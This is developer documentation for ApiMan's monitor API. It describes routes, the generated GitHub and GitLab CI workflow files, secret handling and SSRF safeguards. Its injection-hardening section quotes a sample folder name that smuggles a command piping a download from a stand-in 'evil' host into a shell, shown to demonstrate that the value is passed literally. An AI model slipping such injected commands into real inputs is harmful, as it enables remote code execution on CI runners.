# Monitors: the server API

A monitor runs a collection on a schedule and/or on every pull request, in the CI of the git repository the data
folder lives in (GitHub Actions or GitLab CI), with ApiMan's own headless runner (`server.py run`). It is one workflow
file in that repository; nothing runs on a server of ours. This page is for whoever builds the screens on top
(the "Create monitor" dialog, the secrets wizard, results in the dashboard). The code is `backend/monitors.py`; the
routes are in `backend/http_handler.py` (`monitors_route`).

All routes are under `/api/monitors`, need the session token header like every `/api` call, take and return JSON, and
answer errors as `{"error": "message for the person"}`:

| Status | When |
| --- | --- |
| 400 | invalid input, the data folder isn't in a git repository, a file in the way that ApiMan didn't make |
| 401 | the provider refused the token (or it lacks access) |
| 404 | no such monitor (or the file exists but isn't ApiMan's), no such collection/environment, no report artifact |
| 413 | body too large |
| 502 | the provider failed, redirected somewhere not allowed, or answered something too large or malformed |

ApiMan writes files but never commits or pushes: every answer that changes files lists them in `files`
(`[{path, action: "created" | "updated" | "unchanged" | "deleted"}]`, paths relative to the repository root) so the
screen can hand them to the git flow.

## The monitor object

What `POST /api/monitors` returns as `monitor`, what `GET /api/monitors` lists, and what the file keeps (as one JSON
comment line, so ApiMan reads monitors back without a YAML parser):

```json
{
  "id": "github/orders-smoke",          // provider/slug: how routes name it
  "version": 1,
  "name": "Orders smoke",               // as typed (≤ 80 characters)
  "slug": "orders-smoke",               // from the name: a-z, 0-9 and -, ≤ 40; the file is apiman-monitor-<slug>.yml
  "provider": "github",                 // or "gitlab"
  "path": ".github/workflows/apiman-monitor-orders-smoke.yml",
  "collection": "order-service.json",   // id in the data folder
  "collectionPath": "api/order-service.json",              // relative to the repository root
  "environment": "Staging.json",        // or null
  "environmentPath": "api/environments/Staging.json",
  "dataFolder": "api",                  // the data folder relative to the repository root ("." at the top)
  "folder": null,                       // run only this folder of the collection (by name, the first match depth-first)
  "iterationData": null,                // e.g. "data/rows.csv", relative to the data folder
  "iterationDataPath": null,
  "schedule": "9 6 * * 1-5",            // the cron line written (UTC on GitHub), or null
  "onPullRequest": true,
  "notify": "APIMAN_WEBHOOK_URL",       // the CI secret holding a webhook URL, or null
  "secrets": {"token": "APIMAN_TOKEN"}, // variable -> CI secret passed as --var token=<secret>
  "secretNames": ["APIMAN_TOKEN", "APIMAN_WEBHOOK_URL"],   // every secret the user must create in CI
  "apiman": {"repo": "MrArun005/ApiMan", "tag": "v1.4.1", "commit": "31a7293c4aef9468d5a9ac9713874cb905e82708"},
  "modified": false                     // list/read only: the file differs from what ApiMan would write (hand-edited)
}
```

## Routes

### `GET /api/monitors`: list

Every monitor file ApiMan made in the repository, both providers. Files without ApiMan's marker line are never listed.

```json
{"repoRoot": "/Users/me/api-repo", "dataFolder": "api", "remote": {"host": "github.com", "repo": "acme/api-tests"},
 "monitors": [ /* monitor objects, with "modified" */ ]}
```

Not a git repository: `200 {"repoRoot": null, "message": "Your data folder (...) isn't in a git repository. ...", "monitors": []}`,
so the screen can explain instead of failing. `remote` is parsed from `git remote get-url origin` (https, ssh or
`git@host:owner/repo`), or `null`.

### `POST /api/monitors/variables`: the secrets wizard

Body: `{"collection": "<id>", "environment": "<id>"?, "folder": "<name>"?, "iterationData": "<path>"?}`

```json
{"collection": "Orders.json", "environment": "Staging.json",
 "variables": [
   {"name": "baseUrl", "usedIn": ["url"], "source": "environment", "looksSecret": false, "committedValue": false,
    "ciSecret": false, "supported": true, "secretName": "APIMAN_BASEURL"},
   {"name": "token", "usedIn": ["auth"], "source": "collection", "looksSecret": true, "committedValue": true,
    "ciSecret": true, "supported": true, "secretName": "APIMAN_TOKEN"}],
 "secrets": ["APIMAN_TOKEN"]}
```

- `usedIn`: where `{{name}}` appears: `url`, `header`, `body`, `auth` (any level), `variable` (inside a collection
  variable's value), `environment` (inside an environment value), `script` (`pm.environment.get('x')`,
  `pm.variables.get`, `pm.collectionVariables.get`, `pm.globals.get`). With `folder`, only that folder's requests plus
  what it inherits (the collection's and parent folders' auth and scripts). Built-ins like `{{$guid}}` are left out.
- `source`: who provides a value: `"environment"` or `"collection"` (a non-empty value in that committed file; the
  environment wins, as in a run), `"script"` (a script sets it with `.set(...)` first), `"data"` (a column of the
  iteration data file), or `null` (nobody: CI must).
- `looksSecret`: the name looks like a credential (the same words ApiMan masks in logs: token, password, secret,
  api-key, auth, session...), it's used in auth, or the environment marks it secret.
- `committedValue`: it looks secret and a value for it is committed in a file. ApiMan never returns the value; the
  screen should suggest moving it to a CI secret.
- `ciSecret`: ApiMan's suggestion: make it a CI secret (no value from anywhere, or it looks secret).
- `supported`: whether `--var` can carry it (letters, digits, `_`, `.`, `-`); others get `secretName: null`.
- `secretName`: `APIMAN_<NAME>` upper-cased with other characters as `_`, unique (`api-key` and `api_key` become
  `APIMAN_API_KEY` and `APIMAN_API_KEY_2`) and never one of the job's own `APIMAN_*` settings.

The detection is static: a variable built from string concatenation in a script isn't seen.

### `POST /api/monitors`: create or update a monitor

Body:

| Field | Required | Notes |
| --- | --- | --- |
| `name` | yes | ≤ 80 characters; no `$`, line breaks or control/format characters |
| `provider` | yes | `"github"` or `"gitlab"` |
| `collection` | yes | id in the data folder |
| `environment` | no | id in the data folder |
| `folder` | no | a folder name in the collection (same character rules as `name`, ≤ 200) |
| `iterationData` | no | a `.csv`/`.json` path in the data folder |
| `schedule` | one of these two | a preset (`every-15-minutes`, `hourly`, `daily`, `weekdays`, `weekly`) or a 5-field cron line, numbers only |
| `onPullRequest` | one of these two | `true` runs on every pull request (GitHub) / merge request (GitLab) |
| `secrets` | no | variable names to pass from CI secrets; default: the wizard's `ciSecret` ones; `[]` for none |
| `notify` | no | `{"webhookSecretName": "SLACK_WEBHOOK"}`: the CI secret holding a webhook URL (A-Z, 0-9, `_`; not `GITHUB_*`, `CI_*`, `GITLAB_*`) |
| `dryRun` | no | `true`: validate and return the file without writing anything |
| `replace` | no | `true`: overwrite a different ApiMan monitor whose name gives the same slug (otherwise 400) |

Presets get a minute derived from the slug (GitHub asks to avoid :00; the same monitor always gets the same minute):
`hourly` = `M * * * *`, `daily` = `M 6 * * *`, `weekdays` = `M 6 * * 1-5`, `weekly` = `M 6 * * 1`, `every-15-minutes` =
four minutes an hour. Cron fields: minute 0-59, hour 0-23, day 1-31, month 1-12, weekday 0-6; `*`, `a`, `a-b`, lists
and `/step` on `*` or a range.

Answer:

```json
{"monitor": { /* the monitor object */ },
 "content": "# ApiMan monitor: ...",       // the file's full text
 "files": [{"path": ".github/workflows/apiman-monitor-orders-smoke.yml", "action": "created"}],
 "manualSteps": ["Add these repository secrets (Settings > Secrets and variables > Actions): APIMAN_TOKEN, APIMAN_WEBHOOK_URL.",
                 "Commit and push the workflow file; GitHub runs schedules from the default branch only, in UTC.",
                 "Pull requests from forks don't get secrets, so their runs use only the values committed in your files."],
 "warnings": [],                            // e.g. "api/environments/Staging.json is ignored by git, so CI won't have it: ..."
 "repoRoot": "/Users/me/api-repo", "written": true}
```

Errors (400): the data folder isn't in a git repository; the target file exists without ApiMan's marker ("exists and
wasn't made by ApiMan: rename the monitor or move that file"); a symlinked file or folder in the way; invalid fields.

Saving the same input again writes the same bytes (`action: "unchanged"`), so it never makes a git diff. A new ApiMan
release with a new pinned tag does change the file: that is the upgrade.

### `GET /api/monitors/<provider>/<slug>`: read

`{"monitor": { /* with "modified" */ }, "content": "<file text>"}`. 404 when there is no such file or it isn't ApiMan's.

### `DELETE /api/monitors/<provider>/<slug>`: delete

Deletes only a file carrying ApiMan's marker (404 otherwise). For GitLab it also takes the file out of the
`.gitlab-ci.yml` include block (and deletes `.gitlab-ci.yml` if ApiMan's block was all it held).

```json
{"files": [{"path": ".gitlab/apiman-monitor-orders-smoke.yml", "action": "deleted"},
           {"path": ".gitlab-ci.yml", "action": "deleted"}],
 "manualSteps": ["Delete the pipeline schedule with APIMAN_RUN = orders-smoke in Build > Pipeline schedules."]}
```

### `POST /api/monitors/<provider>/<slug>/runs`: recent runs (read-only)

Body: `{"token": "...", "repo": "owner/name"?, "baseUrl": "https://..."?, "limit": 20?}`

- `token`: a GitHub token that can read Actions (fine-grained: Actions read; classic: `repo` for private repos) or a
  GitLab token with `read_api`. Sent in the body, never in the URL; ApiMan never stores, logs or echoes it.
- `repo`: defaults to the one in `origin`'s URL (which must be on the same host as the API).
- `baseUrl`: for GitHub Enterprise Server (`https://ghe.example.com/api/v3`) or self-hosted GitLab
  (`https://gitlab.example.com/api/v4`). Plain `https://` only: no user, query or fragment. Default
  `https://api.github.com` / `https://gitlab.com/api/v4`.

```json
{"provider": "github", "repo": "acme/api-tests", "monitor": "orders-smoke",
 "runs": [{"id": "101", "number": 7, "status": "failed", "providerStatus": "completed", "conclusion": "failure",
           "url": "https://github.com/acme/api-tests/actions/runs/101", "event": "pull_request", "branch": "fix",
           "commit": "a1b2…", "started": 1764320400.0, "ended": 1764320550.0, "seconds": 150.0}]}
```

`status` is one of `queued`, `running`, `passed`, `failed`, `cancelled`, `skipped` (GitLab also `manual`); times are
Unix seconds like the app's run records. GitHub: the runs of `apiman-monitor-<slug>.yml`. GitLab: the jobs named
`apiman-monitor-<slug>` among the project's latest 100 jobs (`id` is the job id, `number` the pipeline id, `event` the
pipeline source).

### `POST /api/monitors/<provider>/<slug>/runs/<id>/results`: a run's report (read-only)

Same body as above. ApiMan fetches the run's report and summarises it in the shape the app's run history uses
(`runs.robot_summary`): `results.json` when present, else `junit.xml`.

```json
{"id": "101", "kind": "monitor", "monitor": "orders-smoke", "provider": "github", "repo": "acme/api-tests",
 "status": "failed", "source": "results.json", "fetched": 1764320600.1,
 "passed": 1, "failed": 2, "skipped": 0, "http": 2, "httpErrors": 1,
 "target": "Orders", "env": "Staging", "seconds": 1.5,
 "tests": [{"name": "has token", "suite": "Auth / Login", "status": "FAIL", "key": "Auth / Login › has token",
            "ms": null, "message": "expected a token"},
           {"name": "GET request", "suite": "Down", "status": "FAIL", "key": "Down › GET request", "ms": null,
            "message": "connection refused"}]}
```

A request that couldn't be sent is a failing test named `<METHOD> request`; a request without tests is a passing one
named `<METHOD> responded <status>`, as in the JUnit report. With iterations, names carry ` [iteration N]`. `status`
follows `server.py run`'s exit code: failed when a test failed, a request couldn't be sent, or the run broke off.

GitHub: the run's artifact `apiman-monitor-<slug>` is downloaded as a zip. GitLab: the single file
`apiman-reports/results.json` (then `junit.xml`) is fetched from the job's artifacts.

### What the provider calls are allowed to do

The ApiMan server makes these requests, so they are treated as an SSRF surface:

- HTTPS only, certificates checked (`config.tls_context()`), to the API host (api.github.com, gitlab.com or the
  configured `baseUrl`'s host).
- Every address a host resolves to must be public, except the configured `baseUrl` host (which may be on the company
  network: the user chose it). The connection goes to the address that was checked, so a second DNS answer can't
  switch it.
- At most 3 redirects: to the API host itself (token kept), or to the providers' artifact storage
  (`*.blob.core.windows.net`, `*.actions.githubusercontent.com`, `storage.googleapis.com`, or the configured host),
  where the pre-signed URL is followed without the token. Anything else, or `http://`, is refused before connecting.
- API answers ≤ 5 MB, artifact zips ≤ 50 MB, each report ≤ 20 MB. Zips are read in memory, never unpacked to disk: at
  most 50 entries, only `results.json` and `junit.xml` are read, and reads stop at the limit whatever the zip claims.
  `junit.xml` with a DOCTYPE or entity declaration is refused (no external entities, no expansion bombs).
- Error messages say what happened (status, the provider's short message) and never contain the token.

## The generated files

### GitHub: `.github/workflows/apiman-monitor-<slug>.yml`

At the repository root even when the data folder is a subfolder; every path inside is relative to the root. The
example below is the real output for a collection with bearer auth on `{{token}}`, schedule `weekdays`, pull requests
on, and a webhook:

```yaml
# ApiMan monitor: generated by ApiMan. Edit the monitor in ApiMan; changes made here are replaced when it is saved again.
# apiman-monitor: {"apiman":{"commit":"31a7293c4aef9468d5a9ac9713874cb905e82708","repo":"MrArun005/ApiMan","tag":"v1.4.1"},"collection":"order-service.json","collectionPath":"api/order-service.json","dataFolder":"api","environment":"Staging.json","environmentPath":"api/environments/Staging.json","folder":null,"iterationData":null,"iterationDataPath":null,"name":"Orders smoke","notify":"APIMAN_WEBHOOK_URL","onPullRequest":true,"provider":"github","schedule":"9 6 * * 1-5","secrets":{"token":"APIMAN_TOKEN"},"slug":"orders-smoke","version":1}
# ApiMan v1.4.1 is commit 31a7293c4aef9468d5a9ac9713874cb905e82708 of MrArun005/ApiMan; the job checks that before running it.
name: "ApiMan monitor: Orders smoke"

on:
  schedule:
    - cron: "9 6 * * 1-5"
  pull_request:
  workflow_dispatch:

permissions:
  contents: read

concurrency:
  group: apiman-monitor-orders-smoke-${{ github.event.pull_request.number || github.ref }}
  cancel-in-progress: ${{ github.event_name == 'pull_request' }}

jobs:
  monitor:
    runs-on: ubuntu-latest
    timeout-minutes: 30
    env:
      APIMAN_REPO: "MrArun005/ApiMan"
      APIMAN_TAG: "v1.4.1"
      APIMAN_COMMIT: "31a7293c4aef9468d5a9ac9713874cb905e82708"
      APIMAN_MONITOR: "orders-smoke"
      APIMAN_COLLECTION: "api/order-service.json"
      APIMAN_ENVIRONMENT: "api/environments/Staging.json"
      APIMAN_DATA: "api"
      APIMAN_FOLDER: ""
      APIMAN_ITERATION_DATA: ""
      APIMAN_SECRET_VARS: "token=APIMAN_TOKEN"
      APIMAN_WEBHOOK_SECRET: "APIMAN_WEBHOOK_URL"
      PYTHONIOENCODING: "utf-8"
    steps:
      - name: Check out this repository
        uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          persist-credentials: false
      - name: Set up Python
        uses: actions/setup-python@6d4fd22b20465ccc0f7354476588e8df7c9ca0e0 # v7.1.0
        with:
          python-version: "3.12"
      - name: Get ApiMan (pinned release)
        run: |
          set -eu
          : "${APIMAN_HOME:=${RUNNER_TEMP:-/tmp}/apiman}"
          git -c advice.detachedHead=false clone --quiet --depth 1 --branch "$APIMAN_TAG" "https://github.com/$APIMAN_REPO.git" "$APIMAN_HOME"
          got=$(git -C "$APIMAN_HOME" rev-parse HEAD)
          if [ "$got" != "$APIMAN_COMMIT" ]; then
            echo "ApiMan $APIMAN_TAG is commit $got, not the pinned $APIMAN_COMMIT: refusing to run it." >&2
            exit 1
          fi
      - name: Run the collection
        env:
          APIMAN_TOKEN: ${{ secrets.APIMAN_TOKEN }}
        run: |
          set -eu
          set -f
          : "${APIMAN_HOME:=${RUNNER_TEMP:-/tmp}/apiman}"
          mkdir -p apiman-reports
          set -- "$APIMAN_COLLECTION" --data "$APIMAN_DATA" --junit apiman-reports/junit.xml --json apiman-reports/results.json
          if [ -n "$APIMAN_ENVIRONMENT" ]; then set -- "$@" -e "$APIMAN_ENVIRONMENT"; fi
          if [ -n "$APIMAN_FOLDER" ]; then set -- "$@" --folder "$APIMAN_FOLDER"; fi
          if [ -n "$APIMAN_ITERATION_DATA" ]; then set -- "$@" -d "$APIMAN_ITERATION_DATA"; fi
          for pair in $APIMAN_SECRET_VARS; do
            value=$(printenv "${pair#*=}" || true)
            if [ -n "$value" ]; then set -- "$@" --var "${pair%%=*}=$value"; fi
          done
          python3 "$APIMAN_HOME/server.py" run "$@"
      - name: Tell the webhook the run failed
        if: failure()
        env:
          APIMAN_WEBHOOK_URL: ${{ secrets.APIMAN_WEBHOOK_URL }}
          APIMAN_RUN_URL: ${{ github.server_url }}/${{ github.repository }}/actions/runs/${{ github.run_id }}
        run: |
          url=$(printenv "$APIMAN_WEBHOOK_SECRET" || true)
          if [ -z "$url" ]; then
            echo "The $APIMAN_WEBHOOK_SECRET secret isn't set: no notification sent."
            exit 0
          fi
          python3 -c 'import json, os
          try:
              r = json.load(open("apiman-reports/results.json", encoding="utf-8"))
          except Exception:
              r = {}
          print(json.dumps({"monitor": os.environ["APIMAN_MONITOR"], "status": "failed", "collection": r.get("collection"),
                            "passed": r.get("passed"), "failed": r.get("failed"), "requestErrors": r.get("requestErrors"),
                            "error": r.get("error"), "url": os.environ.get("APIMAN_RUN_URL", "")}))' \
            | curl -fs -o /dev/null -m 30 -X POST -H "Content-Type: application/json" --data-binary @- "$url" \
            || echo "The failure notification couldn't be sent."
      - name: Keep the reports
        if: always()
        uses: actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9 # v7.0.2
        with:
          name: apiman-monitor-orders-smoke
          path: apiman-reports/
          if-no-files-found: warn
          retention-days: 30
```

Line by line, the choices:

- **Marker and settings.** Line 1 is the marker; ApiMan only lists, reads, overwrites or deletes files that start with
  it. Line 2 is the monitor's settings as ASCII-only JSON (`ensure_ascii`, so no character can end the comment).
- **Triggers.** `schedule` (UTC; GitHub runs schedules from the default branch only, at most every 5 minutes, and may
  delay them), `pull_request` when asked, and always `workflow_dispatch` so it can be run by hand.
- **Least privilege.** `permissions: contents: read` (enough to check out a private repository), and
  `persist-credentials: false` so the job token isn't left in `.git/config` while the collection runs.
- **No pile-up.** One run per monitor and ref at a time; a newer pull-request run cancels the older one, a scheduled
  run is never cancelled mid-way (GitHub keeps at most one waiting). `timeout-minutes: 30`.
- **ApiMan, pinned.** A shallow clone of `MrArun005/ApiMan` at a release tag, into the runner's temp folder (outside
  the repository, so the data folder scan never sees ApiMan's own example collection), then the commit is compared with
  the one recorded when the file was written: a moved or re-pointed tag stops the job. A shallow clone was chosen over
  the tag's source archive because git can prove which commit it got; an archive can't without a separate checksum.
  The repository slug is one constant (`APIMAN_REPO` in `monitors.py`) for the coming rename.
- **Python and a browser.** `server.py run` needs Python 3 and a Chrome/Chromium/Edge it finds on its own; GitHub's
  `ubuntu-latest` image has Google Chrome, so nothing is installed. Actions are pinned to commits, with the release in
  a comment.
- **The run.** All per-monitor values are in `env:` as quoted strings; the script reads them as `"$VAR"`, builds the
  argument list with `set --` and runs `server.py run <collection> --data <folder> [-e env] [--folder f] [-d data]
  [--var k=v ...] --junit ... --json ...`. Secrets are mapped into the step's environment from
  `${{ secrets.APIMAN_X }}` and added as `--var` only when set, so a missing secret leaves a committed value in place
  rather than blanking it. GitHub masks secret values in the log.
- **Notify.** Only when a step failed and the webhook secret is set: a small JSON summary (monitor, collection, passed,
  failed, request errors, error, run URL) is POSTed with curl. The URL comes from the secret through `printenv`, is
  never echoed, and curl runs silent so its errors can't print it.
- **Reports.** `apiman-reports/junit.xml` and `results.json` are uploaded as the artifact `apiman-monitor-<slug>` even
  when the run fails (`if: always()`), kept 30 days. The results route reads this artifact.

### GitLab: `.gitlab/apiman-monitor-<slug>.yml` and the include block

GitLab reads one `.gitlab-ci.yml`, so the job goes in its own file and ApiMan manages only a marked block that lists
its files:

```yaml
# >>> ApiMan monitors: managed by ApiMan, the lines inside this block are rewritten when a monitor is saved >>>
include:
  - local: ".gitlab/apiman-monitor-orders-smoke.yml"
# <<< ApiMan monitors <<<
```

- No `.gitlab-ci.yml`: ApiMan creates it with only the block (and deletes it again when the last monitor goes).
- A `.gitlab-ci.yml` without its own `include:`: the block is appended after a blank line; the rest of the file is
  never changed, and removing the last monitor restores the file.
- A file ApiMan can't edit safely (its own top-level `include:`, several YAML documents, CRLF line endings, a broken
  block, a symlink): the file is left alone and `manualSteps` gives the exact line to add to its `include:` list,
  e.g. `  - local: ".gitlab/apiman-monitor-orders-smoke.yml"`.
- If the file sets `stages:` without `test`, `manualSteps` says to add it (the job runs in `test`).

The job file has the same header, values and scripts as the GitHub workflow, with these differences:

- `image: python:3.12-bookworm` (Python, git and curl included); `before_script` installs Debian's `chromium`, which
  `server.py run` finds on its own and starts with `--no-sandbox` because the container runs as root (scripts stay in
  ApiMan's own sandbox).
- **Schedules aren't in YAML on GitLab.** They are created in Build → Pipeline schedules (or the API) with the cron
  line, a time zone, the branch, and the variable `APIMAN_RUN=<slug>`; `manualSteps` says so. The job's `rules` run it
  for schedules and manual "Run pipeline" runs carrying that variable (so one schedule runs one monitor), and for merge
  request pipelines when `onPullRequest` is on.
- `resource_group` runs one job per monitor at a time; `timeout: 30m`.
- CI/CD variables (`APIMAN_TOKEN`, the webhook variable) reach the job's environment directly; mark them masked.
  Protected variables reach protected branches only, so merge request runs from other branches don't get them.
- `after_script` sends the webhook when `CI_JOB_STATUS` is `failed`.
- `artifacts: when: always` keeps `apiman-reports/` 30 days, and `reports: junit:` shows the tests in the merge request
  and pipeline views.

### Why user text can't become code

Names, folder names and paths are validated, then appear in exactly one form: a double-quoted YAML string value of an
environment variable (`\` and `"` escaped). The scripts are fixed text, identical for every monitor, and use those
values only as quoted `"$VAR"` arguments, so a folder called `x"; curl evil | sh #` is passed to `--folder` as that
literal string. What is refused: `$` anywhere (GitLab expands `$VAR` in `variables:`, GitHub evaluates `${{ }}`), line
breaks, and control, format and line-separator characters. Variable names passed with `--var` and secret names are
restricted to `[A-Za-z0-9_.-]` and `[A-Z0-9_]`; slugs to `[a-z0-9-]`. `test_server.py` checks that a hostile name leaves
every script byte-identical to a plain one and runs `actionlint` (with shellcheck) over a spread of generated files
when it is installed.
